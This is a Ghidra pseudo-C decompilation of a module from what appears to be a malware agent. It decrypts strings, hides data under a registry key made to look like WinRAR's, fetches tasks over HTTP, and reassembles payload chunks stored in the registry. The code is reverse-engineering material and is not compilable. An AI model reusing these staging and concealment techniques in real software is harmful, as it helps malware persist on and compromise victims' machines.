/*
 * agent/chunk_store.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 2   range: 0x140021f20 - 0x1400226b0
 *
 * decrypted strings in this module:
 *   0x140021f5b  "_chunk_"
 *   0x1400226b0  "Software\WinRAR\Libs"
 */

/* ---- chunkstore_write @ 0x140021f20 ---- */
short * chunkstore_write(undefined8 param_1,byte *param_2,undefined8 param_3,uint *param_4)

{
  short *psVar1;
  undefined1 *puVar2;
  int iVar3;
  uint uVar4;
  LPCSTR lpString2;
  ulonglong uVar5;
  HANDLE pvVar6;
  uint local_354;
  uint local_350;
  int local_34c;
  int local_348;
  int local_344;
  short *local_340;
  longlong local_338;
  int local_32c;
  int local_328;
  undefined1 *local_320;
  uint *local_318;
  short *local_310;
  undefined8 local_308;
  uint local_300;
  int local_2fc;
  int local_2f8;
  int local_2f4;
  short *local_2f0;
  ulonglong local_2e8;
  byte *local_2e0;
  byte *local_2d8;
  int local_2d0;
  undefined4 local_2cc;
  undefined8 local_2c8 [2];
  char *local_2b8;
  undefined8 local_2b0;
  CHAR local_2a8 [64];
  byte local_268 [64];
  byte local_228 [64];
  char local_1e8 [64];
  char local_1a8 [128];
  byte local_128 [264];
  
  local_2c8[0] = DAT_1400c803a;
  strenc_decrypt((longlong)local_2c8,7,&DAT_1400c80c0);
  local_318 = param_4;
  local_308 = param_1;
  local_2e0 = param_2;
  local_2b0 = param_3;
  lpString2 = (LPCSTR)str_1400226b0() /* "Software\WinRAR\Libs" */;
  lstrcpynA(local_2a8,lpString2,0x40);
  local_338 = 0;
  iVar3 = (*DAT_1400ab258)(0xffffffff80000001,local_2a8,&local_338);
  if ((iVar3 != 0) || (local_338 == 0)) {
    return (short *)0x0;
  }
  local_2f4 = 0;
  local_2f8 = 0;
  FUN_140040280(local_1e8,0,0x40);
  local_34c = 0;
  while( true ) {
    local_2cc = 0x100;
    local_2d0 = (*DAT_1400ab260)(local_338,local_34c,local_128,&local_2cc,0,0,0,0);
    if (local_2d0 != 0) break;
    FUN_140002bd0((char *)local_228,"%s_");
    iVar3 = lstrlenA((LPCSTR)local_228);
    iVar3 = FUN_140002730(local_128,local_228,(longlong)iVar3);
    if (iVar3 == 0) {
      iVar3 = lstrlenA((LPCSTR)local_228);
      local_2d8 = local_128 + iVar3;
      local_2b8 = FUN_140002120((char *)local_2d8,(char *)local_2c8);
      if (local_2b8 == (char *)0x0) {
        local_34c = local_34c + 1;
      }
      else {
        local_2e8 = (longlong)local_2b8 - (longlong)local_2d8;
        if ((local_2e8 == 0) || (0x3f < local_2e8)) {
          local_34c = local_34c + 1;
        }
        else {
          FUN_140040280(local_268,0,0x40);
          FUN_1400402e0(local_268,local_2d8,local_2e8);
          local_268[local_2e8] = 0;
          iVar3 = FUN_140002af0(local_268,local_2e0);
          if (iVar3 == 0) {
            local_2f4 = 1;
          }
          else {
            local_2f8 = 1;
            lstrcpynA(local_1e8,(LPCSTR)local_268,0x40);
          }
          local_34c = local_34c + 1;
        }
      }
    }
    else {
      local_34c = local_34c + 1;
    }
  }
  if ((local_2f8 != 0) && (local_1e8[0] != '\0')) {
    FUN_140021110(local_2a8,local_308,local_1e8);
  }
  if (local_2f4 == 0) {
    FUN_140021110(local_2a8,local_308,local_2e0);
    uVar5 = http_fetch_task(local_308,local_2e0,local_2b0,local_2a8);
    if ((uVar5 & 1) == 0) {
      (*DAT_1400ab298)(local_338);
      return (short *)0x0;
    }
    (*DAT_1400ab298)(local_338);
    iVar3 = (*DAT_1400ab248)(0xffffffff80000001,local_2a8,&local_338);
    if ((iVar3 != 0) || (local_338 == 0)) {
      return (short *)0x0;
    }
  }
  local_350 = 0;
  local_340 = (short *)0x0;
  local_2fc = 0;
  local_348 = 0;
  local_328 = 0;
  while( true ) {
    FUN_140002bd0(local_1a8,"%s_%s_chunk_%d");
    local_32c = 0;
    local_354 = 0;
    local_344 = (*DAT_1400ab268)(local_338,0,local_1a8,8,&local_32c,0,&local_354);
    if ((local_344 == 2) || (local_344 == 3)) goto LAB_1400225aa;
    if ((local_344 != 0) || ((local_354 == 0 || (local_32c != 3)))) break;
    local_2fc = 1;
    if (0x300000 < local_350 + local_354) {
      local_348 = 1;
      goto LAB_1400225aa;
    }
    uVar5 = (ulonglong)local_354;
    pvVar6 = GetProcessHeap();
    local_320 = HeapAlloc(pvVar6,0,uVar5);
    if (local_320 == (undefined1 *)0x0) {
      local_348 = 1;
      goto LAB_1400225aa;
    }
    local_300 = local_354;
    local_344 = (*DAT_1400ab268)(local_338,0,local_1a8,8,&local_32c,local_320,&local_300);
    puVar2 = local_320;
    if ((local_344 != 0) || (local_300 != local_354)) {
      pvVar6 = GetProcessHeap();
      HeapFree(pvVar6,0,puVar2);
      local_348 = 1;
      goto LAB_1400225aa;
    }
    uVar4 = local_350 + local_354;
    pvVar6 = GetProcessHeap();
    local_2f0 = HeapAlloc(pvVar6,0,(ulonglong)uVar4);
    puVar2 = local_320;
    if (local_2f0 == (short *)0x0) {
      pvVar6 = GetProcessHeap();
      HeapFree(pvVar6,0,puVar2);
      local_348 = 1;
      goto LAB_1400225aa;
    }
    if (local_340 != (short *)0x0) {
      FUN_1400402e0((undefined1 *)local_2f0,(undefined1 *)local_340,(ulonglong)local_350);
      psVar1 = local_340;
      pvVar6 = GetProcessHeap();
      HeapFree(pvVar6,0,psVar1);
    }
    FUN_1400402e0((undefined1 *)((longlong)local_2f0 + (ulonglong)local_350),local_320,
                  (ulonglong)local_354);
    puVar2 = local_320;
    local_350 = local_354 + local_350;
    local_340 = local_2f0;
    pvVar6 = GetProcessHeap();
    HeapFree(pvVar6,0,puVar2);
    local_328 = local_328 + 1;
  }
  local_348 = 1;
LAB_1400225aa:
  (*DAT_1400ab298)(local_338);
  psVar1 = local_340;
  if ((((local_348 == 0) && (local_2fc != 0)) && (local_340 != (short *)0x0)) && (local_350 != 0)) {
    iVar3 = FUN_1400166c0(local_340,local_350);
    psVar1 = local_340;
    if (iVar3 == 0) {
      pvVar6 = GetProcessHeap();
      HeapFree(pvVar6,0,psVar1);
      if (local_318 != (uint *)0x0) {
        *local_318 = 0;
      }
      local_310 = (short *)0x0;
    }
    else {
      if (local_318 != (uint *)0x0) {
        *local_318 = local_350;
      }
      local_310 = local_340;
    }
  }
  else {
    if (local_340 != (short *)0x0) {
      pvVar6 = GetProcessHeap();
      HeapFree(pvVar6,0,psVar1);
    }
    if (local_318 != (uint *)0x0) {
      *local_318 = 0;
    }
    local_310 = (short *)0x0;
  }
  return local_310;
}

/* ---- str_1400226b0 @ 0x1400226b0 ---- */
longlong str_1400226b0(void)

{
  FUN_1400a4bf0(0x1400a79e0,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xae0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xae0;
}

